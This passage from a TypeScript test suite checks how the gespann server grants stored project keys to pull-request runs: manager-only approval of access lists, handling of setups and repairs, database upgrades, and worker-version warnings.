  gh.files = Array.from({ length: 300 }, (_, i) => ({ filename: `docs/${i}`, status: "modified" }));
  const folder = (path: string, sha: string) => ({ path, sha, mode: "040000", type: "tree" });
  gh.trees.set(gh.current.base.sha, [folder("src", "old"), folder("vendor", "same")]);
  gh.trees.set(HEAD, [folder("search", "new"), folder("vendor", "same")]);
  const entry = { path: "client.ts", sha: "blob", mode: "100644", type: "blob" };
  gh.trees.set("old", [entry]);
  gh.trees.set("new", [entry]);
  assert.deepEqual((await policy(run.id)).grant, ["RAW_KEY", "ON_MISS", "ON_CHANGE"], "large diffs include removed and added paths");
  // A default-branch list that cannot be read is a decision, not an outage: no key, and the reason says what to correct.
  gh.defaultRecipe = "unreadable recipe";
  const res = await internal(`/internal/runs/${run.id}/access-policy`);
  assert.equal(res.status, 200);
  const broken = ((await res.json()) as { pr: AccessPolicy }).pr;
  assert.deepEqual(broken.grant, []);
  assert.match(broken.instruction, /^gespann could not read the access list in \.gespann\/verify\.yml on main: the recipe must be a mapping\. This run gets no project keys\. Correct \.gespann\/verify\.yml on main\.$/);
});

test("the policy reads only the access part: a field it does not know elsewhere changes nothing, one inside an entry grants nothing for that entry", async () => {
  const { gh, db, runs, policy, say, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  const list = `access:\n  - { name: RAW_KEY, about: Raw service, paths: ["src/**"] }\n  - { name: OTHER_KEY, about: Other service, paths: ["src/**"] }\n`;
  gh.defaultRecipe = RECIPE + list;
  for (const name of ["RAW_KEY", "OTHER_KEY"]) db.setAccessKey(projectId, name, SEALED, "hint");
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  const plain = await policy(run.id);
  assert.deepEqual(plain.grant, ["RAW_KEY", "OTHER_KEY"]);
  gh.defaultRecipe = RECIPE + "futureField: 1\nenv2: { anything: [1, 2] }\n" + list;
  assert.deepEqual(await policy(run.id), plain);
  gh.defaultRecipe = RECIPE + list.replace('paths: ["src/**"] }', 'paths: ["src/**"], scope: everything }');
  const ignored = await policy(run.id);
  assert.deepEqual(ignored.grant, ["OTHER_KEY"]);
  assert.deepEqual(ignored.withheld?.map((u) => [u.name, u.withheld]), [["RAW_KEY", true]]);
  assert.match(ignored.withheld![0]!.why, /Its entry in \.gespann\/verify\.yml on main has something this gespann server does not know \(access\[0\]\.scope: unknown field\)/);
});

const withAccess = (...names: string[]) => `${RECIPE}\naccess:\n${names.map((n) => `  - { name: ${n}, about: ${n} service, paths: ["src/**"] }`).join("\n")}\n`;

/** A database as main wrote it: none of the approved-policy columns yet. */
function mainDatabase(build: (db: Db, owner: number) => void): string {
  const file = join(mkdtempSync(join(tmpdir(), "gespann-upgrade-")), "gespann.db");
  const old = new Db(file);
  build(old, old.upsertUser({ github_id: 1, login: "owner", name: null, avatar: null }).id);
  const sql = (old as unknown as { sql: DatabaseSync }).sql;
  sql.exec("drop trigger if exists consume_lite_setup");
  for (const [table, column] of [["projects", "setup_request_by"], ["projects", "access_recipe"], ["projects", "access_origin"], ["projects", "access_by"], ["projects", "access_at"], ["holds", "access_owner"], ["runs", "access_mode"], ["runs", "access_base"], ["jobs", "access_by"]] as const) {
    if (sql.prepare(`select 1 from pragma_table_info('${table}') where name = ?`).get(column)) sql.exec(`alter table ${table} drop column ${column}`);
  }
  sql.close();
  return file;
}

test("upgrade: a carried-over list keeps applying, is marked not reviewed, says when a repair wrote it, and a manager confirms it", async () => {
  // Two projects set up by the agent (no committed .gespann/verify.yml): one whose saved recipe setup wrote
  // last, one whose saved recipe a repair on a pull request kept for the project afterwards.
  let fromSetup = 0, fromRepair = 0;
  const file = mainDatabase((old, owner) => {
    const project = (repo: string, repoId: number) => {
      const id = old.createProject({ owner_id: owner, installation_id: 9, repo, repo_id: repoId, default_branch: "main" });
      old.updateProject(id, { setup: "ready", active: 1, recipe: withAccess("LINEAR_API_KEY") });
      old.setAccessKey(id, "LINEAR_API_KEY", SEALED, "hint");
      const setupJob = old.enqueue(id, "setup");
      old.sql.prepare("update jobs set status = 'done', started = ?, finished = ? where id = ?").run("2026-11-01T00:00:00.000Z", "2026-11-01T00:10:00.000Z", setupJob);
      return id;
    };
    fromSetup = project("o/r", 42);
    fromRepair = project("o/s", 43);
    const runJob = old.enqueue(fromRepair, "run");
    old.sql.prepare("update jobs set status = 'done', started = ?, finished = ?, log = ? where id = ?")
      .run("2026-11-02T00:00:00.000Z", "2026-11-02T00:10:00.000Z", "the fixed recipe works on main too and is kept for the project", runJob);
  });
  const db = new Db(file);
  assert.equal(db.project(fromSetup)!.access_origin, "carried-setup");
  assert.equal(db.project(fromRepair)!.access_origin, "carried-repair");
  const gh = new FakeGithub();
  gh.current = forkPr("MEMBER", HEAD, { head: { sha: HEAD, ref: "topic", repo: { full_name: "o/r" } } });
  gh.defaultRecipe = null;
  gh.headRecipe = null;
  const run = { id: 1, project_id: fromSetup, pr: 7, head: HEAD, base: gh.current.base.sha, base_ref: "main", fork: 0 } as unknown as Run;
  const who = (id: number) => db.user(id)?.login;
  // The second project's repository answers like the first.
  const github = () => ({ asInstallation: (i: number, m: string, path: string) => gh.asInstallation(i, m, path.replace("/repositories/43/", "/repositories/42/")) }) as unknown as Github;
  const policyOf = (id: number, head: { by: string } | null = null) => projectAccessPolicy(db.project(id)!, { ...run, project_id: id }, ["LINEAR_API_KEY"], head, github, "", who);
  const carried = await policyOf(fromSetup);
  assert.deepEqual(carried.pr.grant, ["LINEAR_API_KEY"], "the list applied before the upgrade and keeps applying: no outage");
  assert.match(carried.pr.source ?? "", /^the access list carried over at the upgrade, not reviewed/);
  assert.doesNotMatch(carried.pr.source ?? "", /repair/);
  const repaired = await policyOf(fromRepair);
  assert.deepEqual(repaired.pr.grant, ["LINEAR_API_KEY"]);
  assert.match(repaired.pr.source ?? "", /not reviewed.*a repair on a pull request last wrote it/);
  // A manager's approval of a head without a committed recipe changes nothing and claims nothing.
  const approved = await policyOf(fromSetup, { by: "owner" });
  assert.deepEqual(approved.pr.grant, ["LINEAR_API_KEY"]);
  assert.doesNotMatch(approved.pr.instruction, /approved access list applies|\/gespann test/);
  // A committed recipe on the default branch wins over the saved list.
  gh.defaultRecipe = withAccess("OTHER_KEY");
  assert.deepEqual((await projectAccessPolicy(db.project(fromSetup)!, run, ["LINEAR_API_KEY", "OTHER_KEY"], null, () => gh as unknown as Github, "", who)).pr.grant, ["OTHER_KEY"]);
  gh.defaultRecipe = null;

  // The Setup page shows the state with the list's entries and one action; confirming makes it the manager's.
  const config = loadConfig({ DATA_DIR: mkdtempSync(join(tmpdir(), "gespann-upgrade-app-")), ADMIN_TOKEN: "adm", SESSION_SECRET: SECRET });
  db.setRepos(1, [{ role: "manage", repo_id: 43, installation_id: 9, account: "o", full_name: "o/s", private: false, default_branch: "main" }]);
  db.createSession("u".repeat(64), 1);
  const server = createApp({ config, db, github: () => gh as unknown as Github, githubReady: () => true });
  const call = async <T>(path: string, body?: unknown): Promise<T> => {
    const headers: Record<string, string> = { cookie: `gs=${"u".repeat(64)}` };
    const res = await server.request(`/api/projects/${fromRepair}${path}`, body === undefined ? { headers } : { method: "POST", body: JSON.stringify(body), headers: { ...headers, "x-gespann": "1", "content-type": "application/json" } });
    assert.equal(res.status, 200, await res.clone().text());
    return await res.json() as T;
  };
  type Page = { access_policy: { origin: string; repair: boolean; by: string | null; entries: { name: string; hosts: string[] }[] | null; confirm: { token: string } | null; proposed: unknown } };
  const page = (await call<Page>("")).access_policy;
  assert.equal(page.origin, "carried-repair");
  assert.equal(page.repair, true);
  assert.deepEqual(page.entries?.map((e) => e.name), ["LINEAR_API_KEY"]);
  assert.equal(page.proposed, null);
  assert.ok(page.confirm);
  await call("/access-approve", { token: page.confirm.token, list: "approved" });
  const confirmed = (await call<Page>("")).access_policy;
  assert.deepEqual([confirmed.origin, confirmed.by, confirmed.confirm], ["manager", "owner", null]);
  assert.match((await policyOf(fromRepair)).pr.source ?? "", /^the access list @owner approved on the Setup page$/);
});

test("only a manager changes the approved list: a manager's first setup approves it, later setups and repairs only propose", async () => {
  const { gh, db, say, runs, policy, browser, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  gh.defaultRecipe = null;
  gh.headRecipe = null;
  for (const name of ["OLD_KEY", "NEW_KEY"]) db.setAccessKey(projectId, name, SEALED, "hint");
  db.updateProject(projectId, { setup: "none", recipe: null });
  db.setCodex(1, { codex_state: "connected" });
  // The owner (manager) starts the project's first setup; a current worker writes the recipe; the job ends.
  await browser(() => api(`/projects/${projectId}/setup`, {}));
  const finishSetup = (recipe: string) => workerSetup(db, projectId, recipe, true);
  finishSetup(withAccess("OLD_KEY"));
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  const first = await policy(run.id);
  assert.deepEqual(first.grant, ["OLD_KEY"], "first setup by a manager is zero-click");
  assert.match(first.source ?? "", /a setup @owner started, approved by them/);
  // A second setup, by anyone, and a repair only propose: runs keep the approved list.
  db.updateProject(projectId, { setup: "none" });
  await browser(() => api(`/projects/${projectId}/setup`, {}));
  finishSetup(withAccess("OLD_KEY", "NEW_KEY"));
  const proposed = await policy(run.id);
  assert.deepEqual(proposed.grant, ["OLD_KEY"]);
  assert.match(proposed.instruction, /saved recipe proposes another list: a project manager approves it on the Setup page/);
  type Page = { access_policy: { proposed: { token: string; entries: { name: string }[] } | null; origin: string } };
  const detail = await browser(() => api<Page>(`/projects/${projectId}`));
  assert.deepEqual(detail.access_policy.proposed?.entries.map((e) => e.name), ["OLD_KEY", "NEW_KEY"]);
  // A member who is not a manager cannot approve; a stale token cannot either.
  const member = db.upsertUser({ github_id: 5, login: "member", name: null, avatar: null });
  db.setRepos(member.id, [{ role: "manage", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
  db.createSession("m".repeat(64), member.id);
  await assert.rejects(browser(() => api(`/projects/${projectId}/access-approve`, { token: detail.access_policy.proposed!.token }), "m".repeat(64)), /only a project manager/);
  await assert.rejects(browser(() => api(`/projects/${projectId}/access-approve`, { token: "stale" })), /list changed since the page loaded/);
  assert.deepEqual((await policy(run.id)).grant, ["OLD_KEY"]);
  await browser(() => api(`/projects/${projectId}/access-approve`, { token: detail.access_policy.proposed!.token }));
  assert.deepEqual((await policy(run.id)).grant, ["OLD_KEY", "NEW_KEY"]);
  const after = await browser(() => api<Page>(`/projects/${projectId}`));
  assert.deepEqual([after.access_policy.proposed, after.access_policy.origin], [null, "manager"]);
  // Switching the platform resets the recipe, never the approved list: that stays a manager's to change.
  db.sql.exec("update jobs set status = 'done' where status in ('queued', 'running')");
  await browser(() => api(`/projects/${projectId}/platform`, { platform: "macos" }));
  assert.deepEqual((await policy(run.id)).grant, ["OLD_KEY", "NEW_KEY"]);
});

/** The worker's journal table, which the orchestrator creates in the same database. */
const journal = (db: Db) => db.sql.exec("create table if not exists job_steps (job_id integer not null, key text not null, result text not null, primary key (job_id, key))");

/**
 * What a worker does when a setup ends: writes the recipe with setup = ready, and (a current worker) the same
 * recipe under the job in the same transaction, then marks the job done.
 */
function workerSetup(db: Db, projectId: number, recipe: string, current: boolean, finish = true): number {
  const job = db.jobs(projectId).find((j) => j.kind === "setup" && j.status === "queued")!;
  const stamp = () => new Date().toISOString();
  db.sql.prepare("update jobs set status = 'running', started = ? where id = ?").run(stamp(), job.id);
  db.updateProject(projectId, { setup: "ready", recipe });
  if (current) {
    journal(db);
    db.sql.prepare("insert into job_steps (job_id, key, result) values (?, 'saved-recipe', ?)").run(job.id, JSON.stringify(recipe));
  }
  if (finish) db.sql.prepare("update jobs set status = 'done', finished = ? where id = ?").run(stamp(), job.id);
  return job.id;
}

test("a first setup approves only the recipe that setup itself saved, not what a later setup or a repair wrote before the approval settled", async () => {
  for (const current of [true, false]) {
    const { gh, db, say, runs, policy, browser, projectId } = setup();
    gh.current.head.repo = { full_name: "o/r" };
    gh.defaultRecipe = null;
    gh.headRecipe = null;
    for (const name of ["OLD_KEY", "MEMBER_KEY", "REPAIR_KEY"]) db.setAccessKey(projectId, name, SEALED, "hint");
    db.updateProject(projectId, { setup: "none", recipe: null });
    db.setCodex(1, { codex_state: "connected" });
    const member = db.upsertUser({ github_id: 5, login: "member", name: null, avatar: null });
    db.setRepos(member.id, [{ role: "manage", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
    db.createSession("m".repeat(64), member.id);
    // The manager's first setup ends; nothing has read the policy yet, so the approval has not settled.
    await browser(() => api(`/projects/${projectId}/setup`, {}));
    workerSetup(db, projectId, withAccess("OLD_KEY"), current);
    // Before it settles (the server was down when the job ended), a repair on a run rewrites the recipe.
    const repair = db.enqueue(projectId, "run");
    db.sql.prepare("update jobs set status = 'running', started = ?, log = ? where id = ?").run(new Date().toISOString(), "the fixed recipe works on main too and is kept for the project\n", repair);
    db.updateProject(projectId, { recipe: withAccess("OLD_KEY", "REPAIR_KEY") });
    await say("/gespann test", "MEMBER");
    const approved = await policy(runs()[0]!.id);
    if (current) {
      // A current worker kept the setup's own recipe with the job: exactly that list is approved.
      assert.deepEqual(approved.grant, ["OLD_KEY"], "only the list the manager's own setup saved is approved");
      assert.match(approved.source ?? "", /a setup @owner started, approved by them/);
      assert.match(approved.instruction, /saved recipe proposes another list/);
    } else {
      // An older worker kept nothing: the server cannot tell which recipe that setup produced, so nothing is
      // approved for it, never the repair's list; the Setup page asks a manager to approve the proposal.
      assert.deepEqual(approved.grant, [], "the repair's list is never approved in the setup's name");
      assert.equal(db.project(projectId)!.access_recipe, null);
      assert.match(approved.instruction, /key list is waiting for approval: a project manager approves it on the Setup page \(.*\/projects\/\d+, Outside services\)/);
    }
  }
});

test("two setups a manager started before either settled: the first one's own list is approved", async () => {
  const { db, projectId } = setup();
  db.updateProject(projectId, { setup: "none", recipe: null });
  db.startSetup(projectId, 1);
  workerSetup(db, projectId, withAccess("FIRST_KEY"), true);
  db.updateProject(projectId, { setup: "failed" });
  // The second start settles the first before it queues: the second can never take its place.
  db.startSetup(projectId, 1);
  assert.equal(db.project(projectId)!.access_recipe, withAccess("FIRST_KEY"));
  workerSetup(db, projectId, withAccess("SECOND_KEY"), true);
  db.settleFirstSetup(projectId);
  const p = db.project(projectId)!;
  assert.deepEqual([p.access_recipe, p.access_origin, p.recipe], [withAccess("FIRST_KEY"), "first-setup", withAccess("SECOND_KEY")]);
});

test("a setup's list is approved by itself only when this server recorded a manager starting it and a current worker saved it; every other setup proposes", async () => {
  const { gh, db, say, runs, policy, browser, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  gh.defaultRecipe = null;
  gh.headRecipe = null;
  db.setAccessKey(projectId, "OLD_KEY", SEALED, "hint");
  db.setCodex(1, { codex_state: "connected" });
  const repos = [42, 43, 44, 45, 46, 47].map((id) => ({ role: "manage" as const, repo_id: id, installation_id: 9, account: "o", full_name: `o/r${id}`, private: false, default_branch: "main" }));
  db.setRepos(1, repos);
  const settled = (id: number) => {
    db.settleFirstSetup(id);
    const p = db.project(id)!;
    return [p.access_origin, p.access_by];
  };
  type Page = { access_policy: { proposed: { token: string } | null; first_setup: boolean } };
  const page = (id: number) => browser(() => api<Page>(`/projects/${id}`));
  // An older server added the project and queued its setup, recording nothing (also what an older server does when
  // a member or a manager starts a setup): with either worker, the list only proposes.
  for (const current of [false, true]) {
    const old = db.createProject({ owner_id: 1, installation_id: 9, repo: `o/old${current}`, repo_id: current ? 44 : 45, default_branch: "main" });
    db.sql.prepare("insert into jobs (project_id, kind, status, run_id, created) values (?, 'setup', 'queued', null, ?)").run(old, new Date().toISOString());
    workerSetup(db, old, withAccess("OLD_KEY"), current);
    assert.deepEqual(settled(old), [null, null], "nothing this server recorded says who started it");
    assert.ok((await page(old)).access_policy.proposed, "the Setup page asks a manager to approve it: one click");
  }
  // This server: the owner adds the project before any agent is ready; start-up queues the setup later.
  db.setCodex(1, { codex_state: "none" });
  const { id: added } = await browser(() => api<{ id: number }>("/projects", { installation: 9, repo: 43 }));
  assert.equal(db.jobs(added).length, 0, "no agent yet: the setup waits");
  db.setCodex(1, { codex_state: "connected" });
  db.autoSetup(1); // what start-up does for every owner with a ready agent
  assert.equal((await page(added)).access_policy.first_setup, true);
  workerSetup(db, added, withAccess("OLD_KEY"), true);
  assert.deepEqual(settled(added), ["first-setup", 1], "fully upgraded: zero-click");
  // The same, run by an older worker: the server cannot tell which recipe that setup produced.
  const { id: byOld } = await browser(() => api<{ id: number }>("/projects", { installation: 9, repo: 46 }));
  workerSetup(db, byOld, withAccess("OLD_KEY"), false);
  assert.deepEqual(settled(byOld), [null, null]);
  assert.ok((await page(byOld)).access_policy.proposed);
  // The owner's request binds only the project's very first setup: one an older server queued (it failed), then a
  // platform switch, then this server's start-up queues another: that one proposes.
  db.setCodex(1, { codex_state: "none" });
  const { id: switched } = await browser(() => api<{ id: number }>("/projects", { installation: 9, repo: 47 }));
  db.sql.prepare("insert into jobs (project_id, kind, status, run_id, created, started, finished) values (?, 'setup', 'failed', null, ?, ?, ?)").run(switched, new Date().toISOString(), new Date().toISOString(), new Date().toISOString());
  db.setCodex(1, { codex_state: "connected" });
  db.autoSetup(1);
  workerSetup(db, switched, withAccess("OLD_KEY"), true);
  assert.deepEqual(settled(switched), [null, null]);

  // A member who is not a manager explicitly starts a project's very first setup: it only proposes.
  const member = db.upsertUser({ github_id: 5, login: "member", name: null, avatar: null });
  db.setRepos(member.id, [{ role: "manage", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
  db.createSession("m".repeat(64), member.id);
  db.updateProject(projectId, { setup: "none", recipe: null });
  await browser(() => api(`/projects/${projectId}/setup`, {}), "m".repeat(64));
  workerSetup(db, projectId, withAccess("OLD_KEY"), true);
  await say("/gespann test", "MEMBER");
  const proposed = await policy(runs()[0]!.id);
  assert.deepEqual(proposed.grant, [], "a member's setup proposes; a manager approves it on the Setup page");
  assert.match(proposed.source ?? "", /key list is waiting for approval/);
  assert.match(proposed.instruction, /key list is waiting for approval: a project manager approves it on the Setup page/);
  // A manager's explicit start, run by an older worker: proposes.
  db.updateProject(projectId, { setup: "failed" });
  await browser(() => api(`/projects/${projectId}/setup`, {}));
  workerSetup(db, projectId, withAccess("OLD_KEY"), false);
  assert.deepEqual(settled(projectId), [null, null]);
  // A manager's explicit start, run by a current worker, counts while no list is approved.
  db.updateProject(projectId, { setup: "failed" });
  await browser(() => api(`/projects/${projectId}/setup`, {}));
  workerSetup(db, projectId, withAccess("OLD_KEY"), true);
  assert.deepEqual(settled(projectId), ["first-setup", 1]);
});

test("upgrade: a project without a recipe gets no standing request, so no later setup becomes effective by itself", () => {
  let id = 0;
  const file = mainDatabase((old, owner) => {
    // The first setup failed before the upgrade; nothing is queued.
    id = old.createProject({ owner_id: owner, installation_id: 9, repo: "o/r", repo_id: 42, default_branch: "main" });
    old.updateProject(id, { setup: "failed" });
    const job = old.enqueue(id, "setup");
    old.sql.prepare("update jobs set status = 'failed', started = ?, finished = ? where id = ?").run("2026-11-01T00:00:00.000Z", "2026-11-01T00:10:00.000Z", job);
  });
  const db = new Db(file);
  db.setCodex(1, { codex_state: "connected" });
  // Start-up queues setups only for projects the owner still reads on GitHub (#171).
  db.setRepos(1, [{ role: "manage", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
  // A platform switch, then start-up queues the next setup; a current worker runs it.
  assert.ok(db.switchPlatform(id, "macos"));
  db.autoSetup(1);
  workerSetup(db, id, withAccess("OLD_KEY"), true);
  assert.equal(db.settleFirstSetup(id), false);
  const p = db.project(id)!;
  assert.deepEqual([p.access_recipe, p.access_origin], [null, null]);
});

test("an approved list is replaced by nothing but a manager's approval: every other writer only proposes", async () => {
  const { gh, db, say, runs, policy, browser, internal, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  gh.defaultRecipe = null;
  gh.headRecipe = null;
  for (const name of ["OLD_KEY", "NEW_KEY"]) db.setAccessKey(projectId, name, SEALED, "hint");
  db.setCodex(1, { codex_state: "connected" });
  const member = db.upsertUser({ github_id: 5, login: "member", name: null, avatar: null });
  db.setRepos(member.id, [{ role: "manage", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
  db.createSession("m".repeat(64), member.id);
  // The owner's list, approved on the Setup page.
  db.updateProject(projectId, { recipe: withAccess("OLD_KEY") });
  type Page = { access_policy: { proposed: { token: string } | null; origin: string; by: string | null } };
  const page = () => browser(() => api<Page>(`/projects/${projectId}`));
  const token = (await page()).access_policy.proposed!.token;
  await browser(() => api(`/projects/${projectId}/access-approve`, { token }));
  const approved = () => {
    const p = db.project(projectId)!;
    return [p.access_recipe, p.access_origin, p.access_by];
  };
  const before = approved();
  assert.deepEqual(before, [withAccess("OLD_KEY"), "manager", 1]);
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  const unchanged = async (writer: string) => {
    db.settleFirstSetup(projectId);
    assert.deepEqual(approved(), before, writer);
    assert.deepEqual((await policy(run.id)).grant, ["OLD_KEY"], writer);
    assert.equal((await page()).access_policy.origin, "manager", writer);
  };
  // A setup a manager starts, run by a current worker, and one a member starts.
  for (const sid of ["s".repeat(64), "m".repeat(64)]) {
    db.updateProject(projectId, { setup: "failed" });
    await browser(() => api(`/projects/${projectId}/setup`, {}), sid);
    workerSetup(db, projectId, withAccess("OLD_KEY", "NEW_KEY"), true);
    await unchanged(`setup by ${sid[0]}`);
    assert.ok((await page()).access_policy.proposed, "the setup's list waits next to the approved one");
  }
  // A repair keeps its fixed recipe for the project (the worker writes it), then its run ends.
  db.updateProject(projectId, { recipe: withAccess("NEW_KEY") });
  db.appendLog(db.jobOfRun(run.id)!.id, "the fixed recipe works on main too and is kept for the project");
  await unchanged("repair");
  // A member asks for suggestions and changes settings through the API.
  await browser(() => api(`/projects/${projectId}/suggest`, {}), "m".repeat(64));
  db.updateProject(projectId, { suggestion: "- check the cart" });
  await browser(() => api(`/projects/${projectId}/viewports`, { viewports: ["desktop"] }), "m".repeat(64)).catch(() => {});
  await unchanged("suggest and settings");
  // The worker reports the run and its end.
  db.updateRun(run.id, { status: "done", outcome: "PASS" });
  const job = db.jobOfRun(run.id)!;
  db.sql.prepare("update jobs set status = 'done', started = ?, finished = ? where id = ?").run(new Date().toISOString(), new Date().toISOString(), job.id);
  await internal(`/internal/runs/${run.id}/report`, {}, "POST");
  assert.equal((await internal(`/internal/jobs/${job.id}/ended`, {}, "POST")).status, 200);
  await unchanged("the worker's report");
  // Only a manager's approval of the proposal replaces it.
  const proposal = (await page()).access_policy.proposed!.token;
  await browser(() => api(`/projects/${projectId}/access-approve`, { token: proposal }));
  assert.deepEqual((await policy(run.id)).grant, ["NEW_KEY"]);
});

test("the target commit the worker merged onto never decides which keys a run gets; the server's own record does", async () => {
  const { gh, db, say, runs, policy, internal, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  gh.defaultRecipe = withAccess("RAW_KEY");
  db.setAccessKey(projectId, "RAW_KEY", SEALED, "hint");
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  assert.equal(run.access_base, gh.current.base.sha, "recorded when the server queued the run");
  // The worker records the commit it merged onto, which the sandbox reported. It never enters the comparison.
  db.updateRun(run.id, { base: "f".repeat(40) });
  assert.deepEqual((await policy(run.id)).grant, ["RAW_KEY"], "compared from the recorded target (the fake answers no other comparison)");
  // A run an older server queued has no record: the target branch's tip is read on GitHub once and recorded.
  db.sql.prepare("update runs set access_base = null where id = ?").run(run.id);
  assert.deepEqual((await policy(run.id)).grant, ["RAW_KEY"]);
  assert.equal(db.run_(run.id)!.access_base, gh.current.base.sha);
  gh.targetTip = "d".repeat(40);
  assert.deepEqual((await policy(run.id)).grant, ["RAW_KEY"], "the recorded target stays when the branch moves on");
  // Unreadable policy sources have an explicit failure class.
  const path = `/internal/runs/${run.id}/access-policy`;
  for (const [upstream, limited, status, reason] of [
    [502, false, 503, "repository unavailable"], [408, false, 504, "timeout"], [403, true, 429, "rate limit"], [403, false, 403, "permission denied"],
  ] as const) {
    gh.asInstallation = async () => { throw new GithubError(upstream, "fixture", undefined, limited); };
    const down = await internal(path);
    assert.equal(down.status, status);
    assert.deepEqual(await down.json(), { error: reason });
  }
});

test("a blocked run ends once even if the worker redelivers its end", async () => {
  const { gh, db, say, runs, internal } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  db.updateRun(run.id, { status: "done", outcome: "BLOCKED", access_mode: "withheld" });
  const job = db.jobOfRun(run.id)!;
  for (let i = 0; i < 2; i++) assert.equal((await internal(`/internal/jobs/${job.id}/ended`, {}, "POST")).status, 200);
  assert.equal(runs().length, 1);
});

test("a run keeps its keys when the target branch moves on after the merge", async () => {
  const { gh, db, say, runs, policy, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  gh.defaultRecipe = withAccess("RAW_KEY");
  db.setAccessKey(projectId, "RAW_KEY", SEALED, "hint");
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  gh.targetTip = "d".repeat(40);
  const moved = await policy(run.id);
  assert.deepEqual(moved.grant, ["RAW_KEY"]);
  assert.equal(moved.notice, undefined);
});

test("a worker older than the server keeps testing as before, and the run, the Setup page and the log say the policy is not in force", async () => {
  const { gh, db, say, runs, internal, browser, projectId } = setup();
  gh.current.head.repo = { full_name: "o/r" };
  db.setAccessKey(projectId, "RAW_KEY", SEALED, "hint");
  await say("/gespann test", "MEMBER");
  const run = runs()[0]!;
  const warnings: string[] = [];
  const warn = console.warn;
  console.warn = (line: string) => void warnings.push(line);
  try {
    const context = (headers?: Record<string, string>) => internal(`/internal/runs/${run.id}/context`, headers);
    const current = await context({ "x-gespann-access-format": "2" });
    assert.equal(current.status, 200);
    assert.equal(((await current.json()) as { accessFormat: number }).accessFormat, 2, "the context announces the protocol to a current worker");
    assert.equal(db.run_(run.id)!.access_mode, null);
    type Page = { access_policy: { legacy_worker: string | null } };
    assert.equal((await browser(() => api<Page>(`/projects/${projectId}`))).access_policy.legacy_worker, null);
    const old = await context();
    assert.equal(old.status, 200, "a project with stored keys is not stopped");
    await context();
    assert.equal(db.run_(run.id)!.access_mode, "legacy-worker");
    assert.equal(warnings.length, 1, "one warning a day, not one per request");
    assert.match(warnings[0]!, /Key rules from the pull request still apply until the worker is upgraded/);
    assert.match((await browser(() => api<Page>(`/projects/${projectId}`))).access_policy.legacy_worker ?? "", /Key rules from the pull request still apply until the worker is upgraded/);
    assert.match(db.jobOfRun(run.id)!.log, /Key rules from the pull request still apply/);
    const { warnAtStart } = await import("../src/server/worker-protocol.ts");
    warnAtStart(db);
    assert.equal(warnings.length, 2, "and at start-up while such a worker is the last one seen");
  } finally {
    console.warn = warn;
  }
});

test("Lite leaves an unattributed recipe pending even when a run or repair saved it", () => {
  const { db } = setup();
  const projectId = db.createLiteProject({ owner_id: 1, source: "/fixture", name: "local", default_branch: "main" });
  db.updateProject(projectId, { recipe: withAccess("SHOP_KEY") });
  assert.equal(db.project(projectId)!.setup_request_by, null);
  assert.equal(db.settleFirstSetup(projectId), false);
  assert.equal(db.project(projectId)!.access_recipe, null);
});

test("a waiting check GitHub created while the project was being deleted is cancelled like the others", async () => {
  const { db, gh, pushed, projectId, hold } = setup();
  const create = gh.createCheck.bind(gh);
  gh.createCheck = async (...args: Parameters<FakeGithub["createCheck"]>) => {
    const id = await create(...args);
    // The deletion commits while GitHub answers: its list of waiting checks does not have this one yet.
    db.markProjectDeleted(projectId, "deleted");
    return id;
  };
  await pushed();
  assert.equal(gh.created.length, 1);
  assert.deepEqual(db.deletionWork("wait_check").map((w) => [w.target, JSON.parse(w.payload).check]), [[projectId, 1]]);
  assert.deepEqual(gh.updates, [], "it is not set to waiting afterwards");
  assert.equal(hold()?.wait_check ?? null, null);
});
